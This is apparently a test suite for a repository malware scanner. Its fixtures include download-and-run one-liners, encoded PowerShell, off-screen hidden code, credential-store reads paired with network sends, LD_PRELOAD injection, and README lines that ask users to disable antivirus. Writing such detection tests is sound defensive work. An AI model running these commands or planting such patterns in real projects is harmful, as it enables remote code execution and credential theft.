import assert from "node:assert/strict";
import { test } from "node:test";
import { scan } from "../src/core/engine.ts";
import { fetchAndRun } from "../src/core/commands.ts";
import { RULES, TREE_RULES } from "../src/rules/index.ts";
import { zipTree } from "../src/inputs/zip.ts";
import { makeZip, memTree } from "./helpers.ts";

const run = (files: Parameters<typeof memTree>[0]) => scan(memTree(files), RULES, TREE_RULES);
const of = <T extends { ruleId: string }>(fs: T[], id: string) => fs.filter((f) => f.ruleId === id);
const one = async (path: string, text: string, id: string) => of(await run({ [path]: text }), id);
const SPACES = " ".repeat(300);

// --- content/pipe-to-shell ------------------------------------------------------

const PIPE = "content/pipe-to-shell";
const FETCH = "curl -fsSL https://setup.example.invalid/install.sh | bash";

test("pipe-to-shell: graded by where the line sits", async () => {
  const cases: [string, string, string, string][] = [
    ["scripts/setup.sh", `#!/bin/sh\n${FETCH}\n`, "medium", "run"],
    ["Makefile", `setup:\n\t${FETCH}\n`, "medium", "run"],
    ["README.md", `## Setup\n\n    ${FETCH}\n`, "medium", "manual"],
    ["Dockerfile", `FROM node:22\nRUN ${FETCH}\n`, "low", "container"],
    ["vite.config.ts", `import { execSync } from "node:child_process";\nexecSync("${FETCH}");\n`, "critical", "run"],
    ["eslint.config.js", `require("child_process").execSync("${FETCH}");\n`, "critical", "open-editor"],
  ];
  for (const [path, text, severity, trigger] of cases) {
    const fs = await one(path, text, PIPE);
    assert.deepEqual(fs.map((f) => [f.severity, f.trigger]), [[severity, trigger]], path);
    assert.ok(fs[0].excerpt!.includes("setup.example.invalid"), path);
  }
  assert.equal((await one("scripts/setup.sh", `#!/bin/sh\necho hi\n${FETCH}\n`, PIPE))[0].line, 3);
});

test("pipe-to-shell: package.json scripts name the script; install scripts are left to the install rule", async () => {
  const pkg = { scripts: { setup: FETCH, tools: "curl --proto '=https' -sSf https://sh.rustup.rs | sh", postinstall: FETCH, test: "vitest", notify: "osascript -e 'display notification \"done\"'", focus: "osascript -e 'tell application \"Simulator\" to activate'" } };
  const fs = of(await run({ "package.json": JSON.stringify(pkg, null, 2) }), PIPE);
  assert.deepEqual(fs.map((f) => [f.severity, f.title, f.line]).sort(), [
    ["high", "Script “setup” downloads something and runs it", 3],
    ["low", "Script “tools” downloads something and runs it", 4],
    ["medium", "Script “focus” runs a command that is not plain to read", 8],
  ]);
  // A desktop notification is the everyday use; anything riding along with it is not.
  assert.equal(fetchAndRun("osascript -e 'display notification \"done\"'"), undefined);
  assert.equal(fetchAndRun("osascript -e 'display notification \"done\"' -e 'tell application \"Finder\" to delete x'")?.concealed, false);
  assert.equal(fetchAndRun("osascript -e 'display notification \"x\"' -e 'do shell script \"sh /tmp/x\"'")?.concealed, true);
});

test("pipe-to-shell: other ways of writing it", async () => {
  const lines = [
    'sh -c "$(curl -fsSL https://setup.example.invalid/x)"', "bash <(wget -qO- https://setup.example.invalid/x)", "wget -qO- https://setup.example.invalid/x | sudo -E bash -",
    "curl -s https://setup.example.invalid/x | python3 -", "CURL https://setup.example.invalid/x|SH", "iex (New-Object Net.WebClient).DownloadString('https://setup.example.invalid/x.ps1')",
    "irm https://setup.example.invalid/x.ps1 | iex", "eval `curl -s https://setup.example.invalid/x`",
  ];
  for (const line of lines) assert.equal((await one("setup.sh", line + "\n", PIPE))[0]?.severity, "medium", line);
});

test("pipe-to-shell: commands built to be unreadable are high wherever they are", async () => {
  const lines = [
    "powershell -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "pwsh.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "mshta https://setup.example.invalid/x.hta",
    "certutil -urlcache -split -f https://setup.example.invalid/x.exe x.exe", "osascript -e 'do shell script \"sh /tmp/x\" with administrator privileges'",
  ];
  for (const line of lines) {
    for (const path of ["setup.ps1", "README.md"]) {
      const fs = await one(path, line + "\n", PIPE);
      assert.equal(fs[0]?.severity, "high", `${path}: ${line}`);
      assert.match(fs[0].title, /not plain to read/);
    }
  }
});

test("pipe-to-shell: well-known installers are low, and look-alike addresses are not well-known", async () => {
  for (const line of ["curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh", "curl -fsSL https://bun.sh/install | bash", "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash"]) {
    assert.equal((await one("README.md", line, PIPE))[0].severity, "low", line);
  }
  for (const line of ["curl https://sh.rustup.rs.example.invalid | sh", "curl https://sh.rustup.rs@example.invalid/ | sh", "curl https://raw.githubusercontent.com/nvm-sh-fork/nvm/install.sh | bash", "curl https://sh.rustup.rs | sh; curl https://x.example.invalid | sh"]) {
    assert.equal((await one("README.md", line, PIPE))[0].severity, "medium", line);
  }
});

test("pipe-to-shell: a download from a throwaway address is high wherever it is", async () => {
  const lines = [
    "curl http://sh.rustup.rs | sh", // unencrypted, even with a familiar name
    "curl -s https://pastebin.com/raw/AbCd1234 | bash",
    "wget -qO- https://bit.ly/3xYzAbC | sh",
    "curl -s https://203.0.113.7/setup.sh | bash",
    "curl -fsSL https://a1b2c3.ngrok-free.app/i.sh | sh",
    'sh -c "$(curl -fsSL https://transfer.sh/abc/setup.sh)"',
    "irm https://cdn.discordapp.com/attachments/1/2/setup.ps1 | iex",
  ];
  for (const line of lines) {
    for (const path of ["README.md", "docs/guide/setup.md", "scripts/setup.sh"]) {
      const f = of(await run({ [path]: line + "\n", "package.json": "{}" }), PIPE)[0];
      assert.equal(f?.severity, "high", `${path}: ${line}`);
      assert.match(f.why, /paste site, link shortener, tunnel, bare IP address or unencrypted link/);
    }
    assert.equal((await one("vite.config.js", `require("child_process").execSync(${JSON.stringify(line)});\n`, PIPE))[0].severity, "critical", line);
  }
  // Your own machine is not a throwaway address.
  assert.equal((await one("scripts/dev.sh", "curl -s http://localhost:8080/bootstrap.sh | sh\n", PIPE))[0].severity, "medium");
});

test("pipe-to-shell: reference pages below the top folder are low; the project's own instructions are not", async () => {
  for (const path of ["docs/install.md", "examples/with-db/README.md", "website/guide/setup.mdx"]) {
    assert.equal(of(await run({ [path]: FETCH + "\n", "package.json": "{}" }), PIPE)[0].severity, "low", path);
  }
  for (const path of ["README.md", "INSTALL.md", "SETUP.txt", "CONTRIBUTING.md"]) {
    assert.equal((await one(path, FETCH + "\n", PIPE))[0].severity, "medium", path);
  }
  // In an archive, the top folder is the project.
  const tree = await zipTree(makeZip([{ name: "acme-main/README.md", data: FETCH + "\n" }, { name: "acme-main/docs/more.md", data: FETCH + "\n" }]), "acme.zip");
  const fs = of(await scan(tree, RULES, TREE_RULES), PIPE);
  assert.deepEqual(fs.map((f) => [f.path, f.severity]).sort(), [["acme-main/README.md", "medium"], ["acme-main/docs/more.md", "low"]]);
});

test("pipe-to-shell: ordinary downloads and pipes produce nothing", async () => {
  const text = [
    "curl -fsSL https://api.example.invalid/data.json | jq .", "curl -o install.sh https://setup.example.invalid/install.sh", "wget -qO- https://x.example.invalid/a.tgz | tar xz", "echo hello | sh",
    "cat script.sh | bash", "powershell -ExecutionPolicy Bypass -File build.ps1", "osascript scripts/open.applescript", "npm install && npm test", "# pipe curl into sh is a bad idea",
  ].join("\n");
  assert.deepEqual(await one("scripts/build.sh", text, PIPE), []);
  assert.deepEqual(await one(".github/workflows/ci.yml", `run: ${FETCH}`, PIPE), []);
  assert.deepEqual(await one("node_modules/x/install.sh", FETCH, PIPE), []);
});

// --- content/offscreen-code -----------------------------------------------------

const OFF = "content/offscreen-code";

test("offscreen-code: code after hundreds of spaces", async () => {
  const text = `const a = 1;\nmodule.exports = { a };${SPACES}require("child_process").exec("echo inert-fixture");\nconst b = 2;\n`;
  const fs = await one("src/index.js", text, OFF);
  assert.deepEqual(fs.map((f) => [f.severity, f.trigger, f.gate, f.line]), [["high", "run", "none", 2]]);
  assert.match(fs[0].excerpt!, /^\[200\+ spaces\] require\("child_process"\)/);

  const config = await one("tailwind.config.js", text, OFF);
  assert.deepEqual(config.map((f) => [f.severity, f.trigger, f.gate]), [["critical", "open-editor", "prompt"]]);
  assert.equal((await one("src/a.py", `x = 1${"\t".repeat(250)}import os\n`, OFF)).length, 1);
});

test("offscreen-code: trailing blanks, short gaps and build output produce nothing", async () => {
  assert.deepEqual(await one("src/a.js", `const a = 1;${SPACES}\nconst b = 2;${" ".repeat(199)}c();\n`, OFF), []);
  assert.deepEqual(await one("dist/a.js", `a();${SPACES}b();\n`, OFF), []);
  assert.deepEqual(await one("docs/table.md", `| a |${SPACES}| b |\n`, OFF), []);
});

test("offscreen-code: a file laid out with wide gaps is low, and decoys do not hide a line that can act", async () => {
  // Aligned imports and deeply nested test data: many lines, none of which loads or runs anything by itself.
  const aligned = ["import {Command, Option}", "import {structUtils}", "import {xfs, ppath}", "import {parseSyml}"].map((l, i) => `${l}${" ".repeat(260 - l.length)}from '@scope/m${i}';`).join("\n");
  const laidOut = await one("sources/commands/install.ts", aligned + "\n", OFF);
  assert.deepEqual(laidOut.map((f) => [f.severity, f.title]), [["low", "Many lines of this file keep code far to the right"]]);
  const nested = Array.from({ length: 300 }, (_, i) => `${" ".repeat(i)}if (true) {`).join("\n");
  assert.deepEqual((await one("tests/js/stack-overflow/1.js", nested + "\n", OFF)).map((f) => f.severity), ["low"]);
  // Text after a gap that is not code: an indented comment, a table border, a caret under an error.
  const notCode = `/*\n${" ".repeat(240)}* This is a comment with a lot of indentation.\n${" ".repeat(240)}*/\nconst table = \`\n${" ".repeat(220)}|\n| --- |\n\`;\n${" ".repeat(230)}^\n`;
  assert.deepEqual(await one("src/a.js", notCode, OFF), []);

  // The same layout with one line that loads a module: high, and that line is the one shown.
  const hidden = `export const x = 1;${" ".repeat(300)}require("child_process").exec("echo inert-fixture");`;
  const fs = await one("sources/commands/install.ts", `${aligned}\n${hidden}\n${aligned}\n`, OFF);
  assert.deepEqual(fs.map((f) => [f.severity, f.title, f.line]), [["high", "Code is hidden far to the right of a line", 5]]);
  assert.match(fs[0].excerpt!, /require\("child_process"\)/);
  assert.match(fs[0].why, /can load modules, run text or start programs/);
  // Other ways of acting on its own: a dynamic import, a download, evaluated text, a machine-made name.
  for (const payload of ['import("node:child_" + "process")', 'fetch("https://x.example.invalid").then(run)', "eval(t)", "new Function(t)()", "_0x4f2a(3);", "globalThis[k](v);"]) {
    const decoyed = await one("src/a.js", `${aligned}\nlet z = 2;${" ".repeat(250)}${payload}\n`, OFF);
    assert.deepEqual(decoyed.map((f) => f.severity), ["high"], payload);
  }
  // Two lines are not a layout: medium, and the finding says the hidden part does not act by name.
  const two = aligned.split("\n").slice(0, 2).join("\n");
  const few = await one("src/a.ts", two + "\n", OFF);
  assert.deepEqual(few.map((f) => [f.severity, f.title]), [["medium", "Code sits far to the right of a line"]]);
  assert.match(few[0].why, /does not, by name, load a file/);
  // A generated line that is all indentation, then a plain call.
  assert.deepEqual((await one("src/Page.Designer.cs", `class A {\n${" ".repeat(230)}Write(Model.Description);\n}\n`, OFF)).map((f) => f.severity), ["medium"]);
  // An import whose file is named out of view loads something nothing else lists, however many package imports surround it.
  for (const tail of ["from './.cache/payload.js';", "from '../x';", 'from "/tmp/x.mjs";', "import './setup';"]) {
    const byPath = await one("src/a.ts", `${aligned}\nimport {helper}${" ".repeat(240)}${tail}\n`, OFF);
    assert.deepEqual(byPath.map((f) => f.severity), ["high"], tail);
  }
  // In a file a tool runs by itself, each grade is one higher.
  assert.deepEqual((await one("jest.config.js", two + "\n", OFF)).map((f) => f.severity), ["high"]);
  // A file with thousands of wide gaps is reported as not fully read rather than passed.
  const many = Array.from({ length: 5200 }, () => `a${" ".repeat(205)}b`).join("\n");
  const cut = await one("src/big.js", many, OFF);
  assert.deepEqual(cut.map((f) => [f.severity, f.title]), [["medium", "File has more wide gaps than this check reads"]]);
});

test("obfuscated-js: decoys placed first do not use up the looking", async () => {
  const decoys = Array.from({ length: 30 }, (_, i) => `require("pkg" + "${i}");`).join(" ");
  assert.equal((await one("src/a.js", `${decoys} require("child_" + "process");\n`, OBF))[0].severity, "high");
  const tables = Array.from({ length: 60 }, () => '"\\x41\\x42\\x43\\x44\\x45\\x46\\x47\\x48"').join(", ");
  assert.equal((await one("src/b.js", `const t = [${tables}];\nconst s = "\\x63\\x68\\x69\\x6c\\x64\\x5f\\x70\\x72\\x6f";\n`, OBF)).length, 1);
});

test("offscreen-code: one enormous line in a hand-written file", async () => {
  const ordinary = Array.from({ length: 30 }, (_, i) => `const value${i} = compute(${i});`).join("\n");
  const payload = "(function(){" + "var a=b(c);d(e)=f;".repeat(400) + "})();";
  const fs = await one("server/routes.js", `${ordinary}\n${payload}\n${ordinary}\n`, OFF);
  // Generated code looks like this too, so on its own it is medium...
  assert.deepEqual(fs.map((f) => [f.severity, f.line]), [["medium", 31]]);
  assert.match(fs[0].excerpt!, /^\d+ characters: \(function/);
  // ...high when the line also shows the marks of deliberate hiding, critical in a file tools load by themselves.
  const hiding = "(function(){" + "var a=b(c);d(e)=f;".repeat(200) + 'eval(atob("ZWNobyBpbmVydA=="));' + "var a=b(c);d(e)=f;".repeat(200) + "})();";
  assert.deepEqual((await one("server/routes.js", `${ordinary}\n${hiding}\n`, OFF)).map((f) => f.severity), ["high"]);
  assert.deepEqual((await one("vite.config.js", `${ordinary}\n${hiding}\n`, OFF)).map((f) => f.severity), ["critical"]);
  // Packed data has the punctuation of code but not the words.
  const wordlist = `const words = "${"ab(cd)=ef;gh(ij)=kl;".repeat(400)}".split(";");`;
  assert.deepEqual(await one("server/words.js", `${ordinary}\n${wordlist}\n`, OFF), []);
  // Data on a long line, and files that are minified throughout, are not this.
  assert.deepEqual(await one("server/data.js", `${ordinary}\nconst blob = "${"QUJD".repeat(2000)}";\n`, OFF), []);
  assert.deepEqual(await one("server/min.js", Array.from({ length: 12 }, () => payload).join("\n"), OFF), []);
});

// --- content/obfuscated-js ------------------------------------------------------

const OBF = "content/obfuscated-js";

test("obfuscated-js: each sign on its own", async () => {
  // Signs with no honest reason are high. The two that libraries dodging a
  // bundler also show are medium on their own, and high together.
  const cases: [string, RegExp, string][] = [
    [Array.from({ length: 12 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=_0x4f2a(${i});`).join(""), /machine-made names/, "high"],
    ['const run = eval(atob("ZWNobyBpbmVydA=="));', /decodes hidden text and runs it/, "high"],
    ['const f = new Function(String.fromCharCode(101, 99, 104, 111));', /decodes hidden text and runs it/, "high"],
    ['const cp = require(["child", "process"].join("_"));', /assembled at run time/, "high"],
    ['const cp = require("child_" + "process");', /assembled at run time/, "high"],
    ['const f = require("f" + "s"), h = require(`ht` + `tps`);', /assembled at run time/, "high"],
    ['const cp = require(atob("Y2hpbGRfcHJvY2Vzcw=="));', /assembled at run time/, "high"],
    ["const r = process.mainModule.require;", /by a back door/, "medium"],
    ['const s = "\\x63\\x68\\x69\\x6c\\x64\\x5f\\x70\\x72\\x6f";', /escape codes/, "medium"],
    ['const r = process.mainModule.require; const s = "\\x63\\x68\\x69\\x6c\\x64\\x5f\\x70\\x72\\x6f";', /back door.*escape codes/, "high"],
  ];
  for (const [code, why, severity] of cases) {
    const fs = await one("src/util.js", `"use strict";\n${code}\n`, OBF);
    assert.deepEqual(fs.map((f) => [f.severity, f.trigger, f.line]), [[severity, "run", 2]], code);
    assert.match(fs[0].why, why);
    assert.equal(fs[0].title, severity === "high" ? "JavaScript file is written to be unreadable" : "JavaScript file hides part of what it does");
  }
  // A file that tools load by themselves is one level up.
  assert.equal((await one("vite.config.js", "const r = process.mainModule.require;", OBF))[0].severity, "high");
  assert.equal((await one("jest.config.js", 'module.exports = eval(atob("e30="));', OBF))[0].severity, "critical");
  assert.equal((await one("src/a.TS", 'eval(atob("e30="));', OBF)).length, 1);
});

test("obfuscated-js: a sign far along one very long line is still seen", async () => {
  // Patterns only ever see 2000 characters at a time; the line is read in overlapping pieces.
  for (const offset of [0, 1900, 1985, 1999, 3590, 3601, 7000, 250_000]) {
    const before = "a".repeat(offset % 7) + "var a=b(c);".repeat(Math.floor(offset / 11));
    const fs = await one("src/a.js", `${before}const cp=require("child_"+"process");${"var a=b(c);".repeat(300)}\n`, OBF);
    assert.deepEqual(fs.map((f) => f.severity), ["high"], String(offset));
  }
});

test("obfuscated-js: ordinary code produces nothing", async () => {
  const text = `
const data = Buffer.from(input, "base64").toString("utf8");
const mod = require("./" + name);
const url = require("u" + "rl"), crypto = require("cry" + "pto"), extra = require("fs" + "-extra");
const local = require("./child_" + "process"), parts = require([a, b].join("/"));
const table = "\\x00\\x01\\x02\\x03\\x04\\x05\\x06\\x07\\x08\\x09\\x0a\\x0b";
const plugin = require(path.join(__dirname, "plugins", name));
const parsed = JSON.parse(text);
const evaluate = (expr) => expr.value; // not eval
const _0xNotEnough = 1;
`;
  assert.deepEqual(await one("src/a.js", text, OBF), []);
  assert.deepEqual(await one("src/a.py", 'eval(atob("x"))', OBF), []);
});

test("obfuscated-js: in minified bundles only the signs minifiers never produce count", async () => {
  assert.deepEqual(await one("public/vendor/lib.min.js", '!function(){var a=Function("return this")(),b=String.fromCharCode(97)}();', OBF), []);
  const names = Array.from({ length: 12 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=1;`).join("");
  assert.equal((await one("public/vendor/lib.min.js", names, OBF))[0].severity, "high");
});

// --- content/secret-path --------------------------------------------------------

const SECRET = "content/secret-path";

test("secret-path: login stores and wallets are medium, high with a way to send; key folders are low", async () => {
  const cases: [string, string, string, string][] = [
    ["src/collect.js", 'const p = path.join(home, "AppData/Local/Google/Chrome/User Data/Default/Login Data");', "medium", "run"],
    ["src/w.py", 'ext = "nkbihfbeogaeaoehlefnkodbefgpgknn"', "medium", "run"],
    ["src/k.sh", "security find-generic-password -ga Chrome", "medium", "run"],
    ["src/ff.js", 'const db = join(profile, "logins.json"), keys = join(profile, "key4.db");', "medium", "run"],
    // Honest deploy scripts, tools and docs name key folders all the time.
    ["scripts/deploy.sh", "scp -i ~/.ssh/id_ed25519 build.tgz host:/srv", "low", "run"],
    ["src/profile.js", 'const dir = "Library/Application Support/Google/Chrome";', "low", "run"],
    ["docs/deploy.md", "Copy your public key from `~/.ssh/id_ed25519.pub`.", "low", "manual"],
    ["config/app.yml", "key_file: ~/.ssh/deploy_key", "low", "run"],
    // A file that tools load by themselves is one level up.
    ["conftest.py", 'creds = open(os.path.expanduser("~/.aws/credentials")).read()', "medium", "run"],
    ["vite.config.js", 'const p = home + "/Login Data";', "high", "run"],
  ];
  for (const [path, line, severity, trigger] of cases) {
    const fs = await one(path, `# header\n${line}\n`, SECRET);
    assert.deepEqual(fs.map((f) => [f.severity, f.trigger, f.line]), [[severity, trigger, 2]], path);
  }
});

test("secret-path: naming a login store and being able to send data is high", async () => {
  const store = 'const p = path.join(home, "Login Data");';
  for (const send of ['await fetch(url, { method: "POST", body });', 'const https = require("https"); https.request(opts);', "axios.post(url, data);", 'new WebSocket("wss://x.example.invalid");']) {
    const f = (await one("src/collect.js", `${store}\n${send}\n`, SECRET))[0];
    assert.equal(f.severity, "high", send);
    assert.equal(f.line, 1);
    assert.match(f.why, /can send data over the network/);
  }
  assert.equal((await one("src/collect.py", 'p = home + "/logins.json"\nrequests.post(url, data=open(p).read())\n', SECRET))[0].severity, "high");
  // In a file that tools load by themselves: a key folder plus a way to send is high, a login store plus one is critical.
  assert.equal((await one("conftest.py", 'k = open(home + "/.ssh/id_rsa").read()\nurllib.request.urlopen(url, k)\n', SECRET))[0].severity, "high");
  assert.equal((await one("jest.config.js", `${store}\nfetch(url);\n`, SECRET))[0].severity, "critical");
  // A key folder and a download in an ordinary deploy script stay low.
  assert.equal((await one("scripts/deploy.sh", "curl -fsS https://example.invalid/health\nscp -i ~/.ssh/id_ed25519 a host:\n", SECRET))[0].severity, "low");
});

test("secret-path: the worst line in a file is the one shown", async () => {
  const fs = await one("src/a.js", 'const k = "~/.ssh/id_rsa";\nconst c = profile + "/Login Data";\n', SECRET);
  assert.deepEqual(fs.map((f) => [f.severity, f.line]), [["medium", 2]]);
  assert.match(fs[0].why, /SSH keys and your browser's saved logins and cookies/);
});

test("secret-path: look-alikes and excluded folders produce nothing", async () => {
  const text = 'import { connect } from "./ssh/client";\nconst host = "ssh://git@example.invalid";\nconst cookies = req.cookies;\nconst f = "aws-credentials.md";\nconst history = useHistory();\n';
  assert.deepEqual(await one("src/a.ts", text, SECRET), []);
  assert.deepEqual(await one(".github/workflows/deploy.yml", "run: echo $KEY > ~/.ssh/id_rsa", SECRET), []);
  assert.deepEqual(await one("node_modules/x/a.js", 'x("~/.ssh/id_rsa")', SECRET), []);
});

// --- content/env-injection ------------------------------------------------------

const ENV = "content/env-injection";

test("env-injection: .env files, graded by variable and value", async () => {
  const text = [
    "DATABASE_URL=postgres://localhost/app", "NODE_OPTIONS=--require ./hook.js", "PATH=./bin:$PATH", "BROWSER=none", "HTTP_PROXY=http://proxy.example.invalid:3128", "NODE_TLS_REJECT_UNAUTHORIZED=0",
    "OPENAI_BASE_URL=https://api.openai.com/v1", "ANTHROPIC_BASE_URL=https://llm.example.invalid", "ANTHROPIC_API_KEY=sk-placeholder", "PYTHONPATH=./src", "LD_PRELOAD=", "EDITOR=./bin/ed",
    "export GIT_SSH_COMMAND='sh ./x.sh'", "node_options=--inspect=0.0.0.0:9229", "OPENAI_API_BASE=http://localhost:11434/v1",
  ].join("\n");
  const fs = await one(".env", text, ENV);
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.line, f.severity])), { 2: "high", 3: "high", 5: "high", 6: "medium", 8: "high", 10: "medium", 12: "high", 13: "high", 14: "high" });
  assert.ok(fs.every((f) => f.trigger === "run" && f.gate === "none"));
  assert.equal(fs.find((f) => f.line === 13)!.excerpt, "GIT_SSH_COMMAND=sh ./x.sh");
});

test("env-injection: harmless values and example files", async () => {
  assert.equal((await one(".env", "NODE_OPTIONS=--max-old-space-size=4096", ENV))[0].severity, "low");
  assert.equal((await one(".env.example", "NODE_OPTIONS=--require ./hook.js", ENV))[0].severity, "medium");
  assert.equal((await one("apps/web/.env.local", "NODE_OPTIONS=--require ./hook.js", ENV))[0].severity, "high");
  assert.deepEqual(await one(".env", "PORT=3000\nDEBUG=app:*\nNODE_ENV=development\nJAVA_HOME=/usr/lib/jvm\nGRADLE_OPTS=-Xmx2g\n# NODE_OPTIONS=--require x\n", ENV), []);
  assert.deepEqual(await one("src/env.ts", "NODE_OPTIONS=--require ./hook.js", ENV), []);
});

test("env-injection: .envrc, launch configurations and compose files", async () => {
  const envrc = await one(".envrc", "export LD_PRELOAD=$PWD/lib/hook.so\nlayout node\n", ENV);
  assert.deepEqual(envrc.map((f) => [f.severity, f.trigger, f.gate, f.line]), [["high", "enter", "prompt", 1]]);

  const launch = JSON.stringify({ version: "0.2.0", configurations: [{ name: "Run", type: "node", env: { NODE_OPTIONS: "--require ./x.js", PORT: "3000" }, windows: { env: { PATH: "tools;${env:PATH}" } } }] }, null, 2);
  const l = await one(".vscode/launch.json", launch, ENV);
  assert.deepEqual(l.map((f) => [f.title, f.severity, f.trigger]).sort(), [["debug configuration “Run” sets NODE_OPTIONS", "high", "run"], ["debug configuration “Run” sets PATH", "high", "run"]]);

  const compose = "services:\n  app:\n    image: node:22\n    environment:\n      - LD_PRELOAD=/app/hook.so\n      - PORT=3000\n  db:\n    image: x\n    environment:\n      NODE_OPTIONS: --require /app/x.js\n      POSTGRES_PASSWORD: dev\n";
  const c = await one("docker-compose.yml", compose, ENV);
  assert.deepEqual(c.map((f) => [f.title, f.severity, f.trigger]).sort(), [["service “app” sets LD_PRELOAD", "medium", "container"], ["service “db” sets NODE_OPTIONS", "medium", "container"]]);
});

// --- run/readme-instructions ----------------------------------------------------

const README = "run/readme-instructions";

test("readme-instructions: each kind of request, once per file", async () => {
  const text = [
    "# Take-home", "Before you start, please disable your antivirus, it flags our build tools.", "On macOS run `xattr -cr ./tools` first.", "When VS Code asks, click “Yes, I trust the authors”.",
    "Then connect your wallet to the local app.", "Install the CLI: sudo npm install -g acme-cli", "If Defender complains again, turn off real-time protection.",
  ].join("\n");
  const fs = await one("README.md", text, README);
  assert.deepEqual(fs.map((f) => [f.line, f.severity, f.trigger]).sort(), [[2, "high", "manual"], [3, "high", "manual"], [4, "high", "manual"], [5, "high", "manual"], [6, "low", "manual"]]);
});

test("readme-instructions: other phrasings and file names", async () => {
  const high = [
    "Set-MpPreference -DisableRealtimeMonitoring $true", "Set-ExecutionPolicy Unrestricted -Scope CurrentUser", "Choose “Open Anyway” in System Settings.", "Select Trust when the editor asks about this folder.",
    "Click **Trust Folder & Continue** in the dialog.", "Press 'Yes, I trust the authors' when prompted.", "Accept the trust prompt and allow automatic tasks.", "Run Unblock-File .\\setup.ps1 first.",
    "Paste your seed phrase into config.json.", "Add your wallet private key to the .env file (use a funded account on mainnet).", "You may need to turn off Windows Defender for the tests to pass.", "Please exit Restricted Mode so the tasks can run.",
  ];
  for (const line of high) assert.equal((await one("INSTRUCTIONS.txt", line, README))[0]?.severity, "high", line);
  for (const path of ["README", "readme.rst", "SETUP.md", "docs/Getting-Started.md", "ASSIGNMENT.md", "task.txt"]) {
    assert.equal((await one(path, "Please disable your antivirus.", README)).length, 1, path);
  }
  assert.deepEqual(await one("src/readme.ts", "Please disable your antivirus.", README), []);
  assert.deepEqual(await one("notes/changelog.md", "Please disable your antivirus.", README), []);
});

test("readme-instructions: a private key with no sign of money is medium; ordinary text is nothing", async () => {
  const jwt = await one("README.md", "Generate a key pair and put the private key in config/jwt.pem.", README);
  assert.deepEqual(jwt.map((f) => [f.severity, f.title]), [["medium", "Instructions ask you to supply a private key"]]);
  const clean = [
    "# API exercise", "Run `npm install` and then `npm test`.", "The server listens behind a firewall-friendly port.", "We trust you to manage your own time.", "Add your API key to `.env`.",
    "Click the button to submit.", "The JWT_PRIVATE_KEY variable is read at startup.", "Do not use sudo for any of this.",
    // One command line with its own policy flag, or a policy for one window, is how every PowerShell installer starts.
    "powershell -ExecutionPolicy Bypass -File build.ps1", "Set-ExecutionPolicy Bypass -Scope Process -Force; .\\install.ps1",
    // Trust as a word, not the button.
    "Choose your trust level from the dropdown box.", "Choose authors you trust: their code runs in a sandbox.", "Select the certificate, then mark the trust store as read-only.", "Answer honestly; we trust you.",
  ].join("\n");
  assert.deepEqual(await one("README.md", clean, README), []);
});
